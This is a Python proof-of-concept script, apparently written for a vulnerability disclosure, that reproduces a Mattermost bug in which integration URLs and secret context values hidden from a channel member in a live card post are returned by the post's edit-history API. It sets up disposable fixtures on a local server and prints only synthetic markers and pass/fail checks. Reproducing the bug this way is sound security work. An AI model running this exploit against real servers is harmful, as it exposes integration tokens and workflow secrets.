#!/usr/bin/env python3
"""Reproduce a Mattermost Card edit-history integration disclosure.

Required environment variables:
  MM_ADMIN_LOGIN, MM_ADMIN_PASSWORD
  MM_MEMBER_LOGIN, MM_MEMBER_PASSWORD
  MM_NONMEMBER_LOGIN, MM_NONMEMBER_PASSWORD

Optional:
  MM_BASE_URL (default: http://127.0.0.1:18065)

The two accounts must already exist. The administrator creates disposable
team/channel/post fixtures; the ordinary member is added only to that channel.
Only synthetic markers and boolean assertions are printed.
"""

from __future__ import annotations

import json
import os
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request


BASE_URL = os.environ.get("MM_BASE_URL", "http://127.0.0.1:18065").rstrip("/")
URL_MARKER = "https://integration.invalid/hook?token=SYNTHETIC-SECRET"
CONTEXT_MARKER = "SYNTHETIC-CONTEXT"


class APIError(RuntimeError):
    pass


def request(method: str, path: str, *, token: str | None = None, body=None):
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(BASE_URL + path, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=20) as response:
            raw = response.read()
            parsed = json.loads(raw) if raw else None
            return response.status, parsed, response.headers
    except urllib.error.HTTPError as error:
        raw = error.read()
        try:
            parsed = json.loads(raw) if raw else None
        except json.JSONDecodeError:
            parsed = {"raw": raw.decode(errors="replace")}
        raise APIError(f"{method} {path} returned {error.code}: {parsed}") from error


def response_status(method: str, path: str, *, token: str) -> int:
    req = urllib.request.Request(
        BASE_URL + path, headers={"Authorization": f"Bearer {token}"}, method=method
    )
    try:
        with urllib.request.urlopen(req, timeout=20) as response:
            return response.status
    except urllib.error.HTTPError as error:
        return error.code


def login(login_id: str, password: str) -> tuple[str, dict]:
    status, user, headers = request(
        "POST", "/api/v4/users/login", body={"login_id": login_id, "password": password}
    )
    token = headers.get("Token")
    if status != 200 or not token:
        raise APIError(f"login failed for fixture account {login_id!r}")
    return token, user


def integrations(value) -> list[dict]:
    found = []
    if isinstance(value, dict):
        candidate = value.get("integration")
        if isinstance(candidate, dict):
            found.append(candidate)
        for nested in value.values():
            found.extend(integrations(nested))
    elif isinstance(value, list):
        for nested in value:
            found.extend(integrations(nested))
    return found


def main() -> int:
    required = [
        "MM_ADMIN_LOGIN",
        "MM_ADMIN_PASSWORD",
        "MM_MEMBER_LOGIN",
        "MM_MEMBER_PASSWORD",
        "MM_NONMEMBER_LOGIN",
        "MM_NONMEMBER_PASSWORD",
    ]
    missing = [name for name in required if not os.environ.get(name)]
    if missing:
        print("Missing environment variables: " + ", ".join(missing), file=sys.stderr)
        return 2

    admin_token, _ = login(os.environ["MM_ADMIN_LOGIN"], os.environ["MM_ADMIN_PASSWORD"])
    member_token, member = login(os.environ["MM_MEMBER_LOGIN"], os.environ["MM_MEMBER_PASSWORD"])
    nonmember_token, _ = login(
        os.environ["MM_NONMEMBER_LOGIN"], os.environ["MM_NONMEMBER_PASSWORD"]
    )
    suffix = secrets.token_hex(5)

    _, team, _ = request(
        "POST",
        "/api/v4/teams",
        token=admin_token,
        body={"display_name": f"PoC {suffix}", "name": f"poc-{suffix}", "type": "O"},
    )
    request(
        "POST",
        f"/api/v4/teams/{team['id']}/members",
        token=admin_token,
        body={"team_id": team["id"], "user_id": member["id"]},
    )
    _, channel, _ = request(
        "POST",
        "/api/v4/channels",
        token=admin_token,
        body={
            "team_id": team["id"],
            "display_name": f"Private PoC {suffix}",
            "name": f"private-poc-{suffix}",
            "type": "P",
        },
    )
    request(
        "POST",
        f"/api/v4/channels/{channel['id']}/members",
        token=admin_token,
        body={"user_id": member["id"]},
    )

    props = {
        "attachments": [
            {
                "text": "Synthetic action fixture",
                "actions": [
                    {
                        "id": "synthetic-action",
                        "name": "Run",
                        "type": "button",
                        "integration": {
                            "url": URL_MARKER,
                            "context": {"workflow_secret": CONTEXT_MARKER},
                        },
                    }
                ],
            }
        ]
    }
    _, created, _ = request(
        "POST",
        "/api/v4/posts",
        token=admin_token,
        body={
            "channel_id": channel["id"],
            "message": "card before edit",
            "type": "card",
            "props": props,
        },
    )
    request(
        "PUT",
        f"/api/v4/posts/{created['id']}/patch",
        token=admin_token,
        body={"message": "card after edit"},
    )

    _, live_post, _ = request("GET", f"/api/v4/posts/{created['id']}", token=member_token)
    _, history, _ = request(
        "GET", f"/api/v4/posts/{created['id']}/edit_history", token=member_token
    )
    live_integrations = integrations(live_post)
    history_integrations = integrations(history)
    history_serialized = json.dumps(history, sort_keys=True)
    nonmember_history_status = response_status(
        "GET", f"/api/v4/posts/{created['id']}/edit_history", token=nonmember_token
    )
    _, client_config, _ = request(
        "GET", "/api/v4/config/client?format=old", token=member_token
    )

    result = {
        "affected_version": client_config.get("Version", "unknown"),
        "member_live_post_exposed_integration": bool(live_integrations),
        "member_edit_history_exposed_integration": bool(history_integrations),
        "history_exposed_url_marker": URL_MARKER in history_serialized,
        "history_exposed_context_marker": CONTEXT_MARKER in history_serialized,
        "history_versions": len(history),
        "nonmember_edit_history_status": nonmember_history_status,
    }
    print(json.dumps(result, indent=2, sort_keys=True))

    passed = (
        not result["member_live_post_exposed_integration"]
        and result["member_edit_history_exposed_integration"]
        and result["history_exposed_url_marker"]
        and result["history_exposed_context_marker"]
        and result["history_versions"] >= 1
        and result["nonmember_edit_history_status"] == 403
    )
    print("RESULT: " + ("PASS - disclosure reproduced" if passed else "FAIL - not reproduced"))
    return 0 if passed else 1


if __name__ == "__main__":
    raise SystemExit(main())
